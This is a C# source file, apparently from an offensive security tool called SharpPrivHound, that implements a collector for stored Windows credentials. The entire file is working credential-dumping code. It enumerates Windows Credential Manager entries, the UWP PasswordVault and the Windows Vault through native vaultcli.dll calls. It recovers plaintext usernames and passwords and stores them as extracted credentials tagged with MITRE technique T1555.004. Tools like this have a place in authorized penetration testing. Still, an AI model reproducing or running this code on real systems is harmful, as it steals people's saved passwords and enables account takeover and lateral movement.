using System;
using System.Collections.Generic;
using System.Collections;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using SharpPrivHound.Interfaces;
using SharpPrivHound.Utils;

namespace SharpPrivHound.Collectors
{
    public class WindowsCredentialCollector : ICollector
    {
        public string Name => "WindowsCredentials";
        public void PrintConsole(GraphBuilder graph) => CollectorConsole.PrintSection(graph, Name);

        [StructLayout(LayoutKind.Sequential)]
        private struct VaultItemWin8
        {
            public Guid SchemaId;
            public IntPtr FriendlyName;
            public IntPtr Resource;
            public IntPtr Identity;
            public IntPtr Authenticator;
            public IntPtr PackageSid;
            public ulong LastModified;
            public uint Flags;
            public uint PropertiesCount;
            public IntPtr Properties;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct VaultItemWin7
        {
            public Guid SchemaId;
            public IntPtr FriendlyName;
            public IntPtr Resource;
            public IntPtr Identity;
            public IntPtr Authenticator;
            public ulong LastModified;
            public uint Flags;
            public uint PropertiesCount;
            public IntPtr Properties;
        }

        [StructLayout(LayoutKind.Explicit)]
        private struct VaultElement
        {
            [FieldOffset(0)]
            public Guid SchemaElementId;
            [FieldOffset(8)]
            public int Type;
        }

        [DllImport("vaultcli.dll", SetLastError = true)]
        private static extern int VaultEnumerateVaults(int offset, ref int vaultCount, ref IntPtr vaultGuids);

        [DllImport("vaultcli.dll", SetLastError = true)]
        private static extern int VaultOpenVault(ref Guid vaultGuid, uint offset, ref IntPtr vaultHandle);

        [DllImport("vaultcli.dll", SetLastError = true)]
        private static extern int VaultEnumerateItems(IntPtr vaultHandle, int chunkSize,
            ref int itemCount, ref IntPtr itemPointer);

        [DllImport("vaultcli.dll", EntryPoint = "VaultGetItem", SetLastError = true)]
        private static extern int VaultGetItemWin8(IntPtr vaultHandle, ref Guid schemaId,
            IntPtr resource, IntPtr identity, IntPtr packageSid, IntPtr zero, int arg6,
            ref IntPtr passwordVaultItem);

        [DllImport("vaultcli.dll", EntryPoint = "VaultGetItem", SetLastError = true)]
        private static extern int VaultGetItemWin7(IntPtr vaultHandle, ref Guid schemaId,
            IntPtr resource, IntPtr identity, IntPtr zero, int arg5, ref IntPtr passwordVaultItem);

        public void Execute(GraphBuilder graph)
        {
            Logger.Status("Checking Windows Credential Manager and Vault...", "info");
            int count = 0;
            count += CheckCredentialManager(graph);
            count += CheckUwpPasswordVault(graph);
            count += CheckWindowsVault(graph);

            Logger.Status($"Found {count} Windows credential source(s)",
                count > 0 ? "finding" : "info");
        }

        private int CheckCredentialManager(GraphBuilder graph)
        {
            int count = 0;
            IntPtr credentialArray = IntPtr.Zero;
            string currentUserId = graph.NewId("user", Environment.UserName);

            try
            {
                uint credentialCount;
                if (!NativeMethods.CredEnumerate(null, 0, out credentialCount, out credentialArray))
                    return 0;

                int pointerSize = IntPtr.Size;
                for (uint i = 0; i < credentialCount; i++)
                {
                    IntPtr credentialPointer = Marshal.ReadIntPtr(
                        credentialArray, checked((int)(i * (uint)pointerSize)));
                    NativeMethods.CREDENTIAL credential =
                        (NativeMethods.CREDENTIAL)Marshal.PtrToStructure(
                            credentialPointer, typeof(NativeMethods.CREDENTIAL));

                    string target = credential.TargetName;
                    string username = credential.UserName;
                    string password = ReadCredentialBlob(
                        credential.CredentialBlob, (int)credential.CredentialBlobSize);

                    string credentialId = graph.NewId("wincred",
                        $"{target}|{username}|{credential.TargetAlias}|{credential.Type}");
                    graph.AddNode(credentialId, new[] { "PHStoredCredential" },
                        new Dictionary<string, object>
                        {
                            { "name", $"WINCRED:{target ?? "UNKNOWN"}@{graph.Hostname}" },
                            { "source", "Windows Credential Manager" },
                            { "target", target },
                            { "username", username },
                            { "credential_type", credential.Type },
                            { "persist", credential.Persist },
                            { "hostname", graph.Hostname }
                        });
                    graph.AddEdge(currentUserId, credentialId, "PHHasStoredCreds",
                        new Dictionary<string, object>
                        {
                            { "mitre", "T1555.004" },
                            { "source", "Windows Credential Manager" }
                        });

                    graph.AddFinding("WindowsCredentialManager", "MEDIUM",
                        $"Windows Credential Manager entry: {target ?? "UNKNOWN"}",
                        "Review the target and validate the username/password through an authorized login path.");

                    if (!string.IsNullOrEmpty(username) && !string.IsNullOrEmpty(password))
                    {
                        graph.AddExtractedCredential(new Dictionary<string, string>
                        {
                            { "source", "WindowsCredentialManager" },
                            { "username", username },
                            { "password", password },
                            { "nodeId", credentialId }
                        });
                    }

                    count++;
                }
            }
            catch (Exception ex)
            {
                Logger.Status($"Credential Manager enumeration error: {ex.Message}", "warn");
            }
            finally
            {
                if (credentialArray != IntPtr.Zero)
                    NativeMethods.CredFree(credentialArray);
            }
            return count;
        }

        private int CheckUwpPasswordVault(GraphBuilder graph)
        {
            int count = 0;
            string currentUserId = graph.NewId("user", Environment.UserName);

            try
            {
                Type vaultType = Type.GetType(
                    "Windows.Security.Credentials.PasswordVault, Windows, ContentType=WindowsRuntime");
                if (vaultType == null) return 0;

                object vault = Activator.CreateInstance(vaultType);
                MethodInfo retrieveAll = vaultType.GetMethod("RetrieveAll");
                if (retrieveAll == null) return 0;

                IEnumerable credentialList = retrieveAll.Invoke(vault, null) as IEnumerable;
                if (credentialList == null) return 0;

                foreach (object credential in credentialList)
                {
                    Type credentialType = credential.GetType();
                    string resource = GetPropertyText(credentialType, credential, "Resource");
                    string username = GetPropertyText(credentialType, credential, "UserName");

                    MethodInfo retrievePassword = credentialType.GetMethod("RetrievePassword");
                    retrievePassword?.Invoke(credential, null);
                    string password = GetPropertyText(credentialType, credential, "Password");

                    string credentialId = graph.NewId("uwpcred",
                        $"{resource}|{username}");
                    graph.AddNode(credentialId, new[] { "PHStoredCredential" },
                        new Dictionary<string, object>
                        {
                            { "name", $"UWPVAULT:{resource ?? "UNKNOWN"}@{graph.Hostname}" },
                            { "source", "UWP PasswordVault" },
                            { "resource", resource },
                            { "username", username },
                            { "hostname", graph.Hostname }
                        });
                    graph.AddEdge(currentUserId, credentialId, "PHHasStoredCreds",
                        new Dictionary<string, object>
                        {
                            { "mitre", "T1555.004" },
                            { "source", "UWP PasswordVault" }
                        });

                    if (!string.IsNullOrEmpty(username) && !string.IsNullOrEmpty(password))
                    {
                        graph.AddExtractedCredential(new Dictionary<string, string>
                        {
                            { "source", "UWPPasswordVault" },
                            { "username", username },
                            { "password", password },
                            { "nodeId", credentialId }
                        });
                    }

                    graph.AddFinding("UwpPasswordVault", "HIGH",
                        $"UWP PasswordVault credential: {resource ?? "UNKNOWN"}",
                        "Validate the recovered credential through the existing login validation collector.");
                    count++;
                }
            }
            catch (Exception ex)
            {
                Logger.Status($"UWP PasswordVault enumeration error: {ex.Message}", "warn");
            }
            return count;
        }

        private int CheckWindowsVault(GraphBuilder graph)
        {
            int count = 0;
            IntPtr vaultGuidPointer = IntPtr.Zero;
            string currentUserId = graph.NewId("user", Environment.UserName);

            try
            {
                int vaultCount = 0;
                int status = VaultEnumerateVaults(0, ref vaultCount, ref vaultGuidPointer);
                if (status != 0 || vaultCount == 0) return 0;

                bool win8OrLater = Environment.OSVersion.Version.Major > 6 ||
                    (Environment.OSVersion.Version.Major == 6 &&
                     Environment.OSVersion.Version.Minor >= 2);

                IntPtr guidPointer = vaultGuidPointer;
                for (int i = 0; i < vaultCount; i++)
                {
                    Guid vaultGuid = (Guid)Marshal.PtrToStructure(guidPointer, typeof(Guid));
                    guidPointer = IntPtr.Add(guidPointer, Marshal.SizeOf(typeof(Guid)));

                    IntPtr vaultHandle = IntPtr.Zero;
                    status = VaultOpenVault(ref vaultGuid, 0, ref vaultHandle);
                    if (status != 0) continue;

                    int itemCount = 0;
                    IntPtr itemPointer = IntPtr.Zero;
                    status = VaultEnumerateItems(vaultHandle, 512, ref itemCount, ref itemPointer);
                    if (status != 0 || itemCount == 0) continue;

                    IntPtr currentItem = itemPointer;
                    int itemSize = Marshal.SizeOf(win8OrLater ? typeof(VaultItemWin8) : typeof(VaultItemWin7));

                    for (int j = 0; j < itemCount; j++)
                    {
                        Guid schemaId;
                        IntPtr resourcePointer;
                        IntPtr identityPointer;
                        IntPtr authenticatorPointer;
                        IntPtr packageSidPointer = IntPtr.Zero;

                        if (win8OrLater)
                        {
                            VaultItemWin8 item = (VaultItemWin8)Marshal.PtrToStructure(
                                currentItem, typeof(VaultItemWin8));
                            schemaId = item.SchemaId;
                            resourcePointer = item.Resource;
                            identityPointer = item.Identity;
                            authenticatorPointer = item.Authenticator;
                            packageSidPointer = item.PackageSid;
                        }
                        else
                        {
                            VaultItemWin7 item = (VaultItemWin7)Marshal.PtrToStructure(
                                currentItem, typeof(VaultItemWin7));
                            schemaId = item.SchemaId;
                            resourcePointer = item.Resource;
                            identityPointer = item.Identity;
                            authenticatorPointer = item.Authenticator;
                        }

                        IntPtr passwordItem = IntPtr.Zero;
                        status = win8OrLater
                            ? VaultGetItemWin8(vaultHandle, ref schemaId, resourcePointer,
                                identityPointer, packageSidPointer, IntPtr.Zero, 0, ref passwordItem)
                            : VaultGetItemWin7(vaultHandle, ref schemaId, resourcePointer,
                                identityPointer, IntPtr.Zero, 0, ref passwordItem);

                        if (status != 0 || passwordItem == IntPtr.Zero)
                        {
                            currentItem = IntPtr.Add(currentItem, itemSize);
                            continue;
                        }

                        object passwordItemObject = Marshal.PtrToStructure(passwordItem,
                            win8OrLater ? typeof(VaultItemWin8) : typeof(VaultItemWin7));
                        IntPtr passwordPointer = win8OrLater
                            ? ((VaultItemWin8)passwordItemObject).Authenticator
                            : ((VaultItemWin7)passwordItemObject).Authenticator;

                        string resource = ReadVaultElement(resourcePointer);
                        string identity = ReadVaultElement(identityPointer);
                        string password = ReadVaultElement(passwordPointer);

                        string credentialId = graph.NewId("vaultcred",
                            $"{vaultGuid}|{schemaId}|{resource}|{identity}");
                        graph.AddNode(credentialId, new[] { "PHStoredCredential" },
                            new Dictionary<string, object>
                            {
                                { "name", $"VAULT:{resource ?? "UNKNOWN"}@{graph.Hostname}" },
                                { "source", "Windows Vault" },
                                { "resource", resource },
                                { "username", identity },
                                { "vault_guid", vaultGuid.ToString() },
                                { "hostname", graph.Hostname }
                            });
                        graph.AddEdge(currentUserId, credentialId, "PHHasStoredCreds",
                            new Dictionary<string, object>
                            {
                                { "mitre", "T1555.004" },
                                { "source", "Windows Vault" }
                            });

                        if (!string.IsNullOrEmpty(identity) && !string.IsNullOrEmpty(password))
                        {
                            graph.AddExtractedCredential(new Dictionary<string, string>
                            {
                                { "source", "WindowsVault" },
                                { "username", identity },
                                { "password", password },
                                { "nodeId", credentialId }
                            });
                        }

                        graph.AddFinding("WindowsVault", "HIGH",
                            $"Windows Vault credential: {resource ?? "UNKNOWN"}",
                            "Validate the recovered credential through the existing login validation collector.");
                        count++;
                        currentItem = IntPtr.Add(currentItem, itemSize);
                    }
                }
            }
            catch (Exception ex)
            {
                Logger.Status($"Windows Vault enumeration error: {ex.Message}", "warn");
            }
            return count;
        }

        private static string ReadCredentialBlob(IntPtr pointer, int length)
        {
            if (pointer == IntPtr.Zero || length <= 0) return null;
            try
            {
                byte[] bytes = new byte[length];
                Marshal.Copy(pointer, bytes, 0, length);
                return Encoding.Unicode.GetString(bytes).TrimEnd('\0');
            }
            catch
            {
                return null;
            }
        }

        private static string ReadVaultElement(IntPtr elementPointer)
        {
            if (elementPointer == IntPtr.Zero) return null;
            try
            {
                VaultElement element = (VaultElement)Marshal.PtrToStructure(
                    elementPointer, typeof(VaultElement));
                IntPtr valuePointer = IntPtr.Add(elementPointer, 16);

                if (element.Type == 7)
                {
                    IntPtr stringPointer = Marshal.ReadIntPtr(valuePointer);
                    return Marshal.PtrToStringUni(stringPointer);
                }
            }
            catch { }
            return null;
        }

        private static string GetPropertyText(Type type, object instance, string propertyName)
        {
            PropertyInfo property = type.GetProperty(propertyName);
            return property?.GetValue(instance, null)?.ToString();
        }
    }
}
